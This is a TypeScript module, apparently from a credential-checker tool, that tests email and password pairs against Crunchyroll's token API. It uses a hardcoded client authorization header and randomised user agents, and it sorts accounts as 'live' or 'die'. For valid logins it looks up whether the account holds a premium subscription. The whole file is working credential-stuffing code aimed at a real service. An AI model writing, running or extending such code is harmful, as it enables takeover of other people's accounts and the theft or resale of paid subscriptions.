import axios from 'axios';
import { randomUserAgent } from '../checkers/utils';

export async function checkCrunchyroll(email: string, password: string): Promise<{ status: 'live' | 'die' | 'error'; details?: any; message?: string }> {
  try {
    const response = await axios.post('https://beta-api.crunchyroll.com/auth/v1/token', 
      new URLSearchParams({
        'username': email,
        'password': password,
        'grant_type': 'password',
        'scope': 'offline_access',
        'device_id': 'random_device_id',
        'device_name': 'Chrome',
        'device_type': 'browser'
      }).toString(),
      {
        headers: {
          'Authorization': 'Basic d212Y21mZ29mYnd6YmJud2F6anI6Ym9yS3ZueXpSUE96Y09vS1pSbk93S3ZueXpSUE96Y09vS1pSbk93',
          'Content-Type': 'application/x-www-form-urlencoded',
          'User-Agent': randomUserAgent()
        },
        timeout: 10000,
        validateStatus: () => true
      }
    );

    if (response.status === 200) {
      const accessToken = response.data.access_token;
      const profileResponse = await axios.get('https://beta-api.crunchyroll.com/subs/v1/subscriptions/me', {
        headers: {
          'Authorization': `Bearer ${accessToken}`,
          'User-Agent': randomUserAgent()
        },
        validateStatus: () => true
      });

      const hasSub = profileResponse.status === 200 && profileResponse.data?.total > 0;
      
      return { 
        status: 'live', 
        message: hasSub ? 'Premium Account' : 'Free Account',
        details: {
          subscription: hasSub ? 'PREMIUM' : 'FREE',
          type: profileResponse.data?.data?.[0]?.subscription_type || 'None'
        }
      };
    } else if (response.status === 401 || response.status === 400) {
      return { status: 'die', message: 'Invalid credentials' };
    } else {
      return { status: 'die', message: `Failed: ${response.status}` };
    }
  } catch (error: any) {
    return { status: 'error', message: `Network Error: ${error.message}` };
  }
}
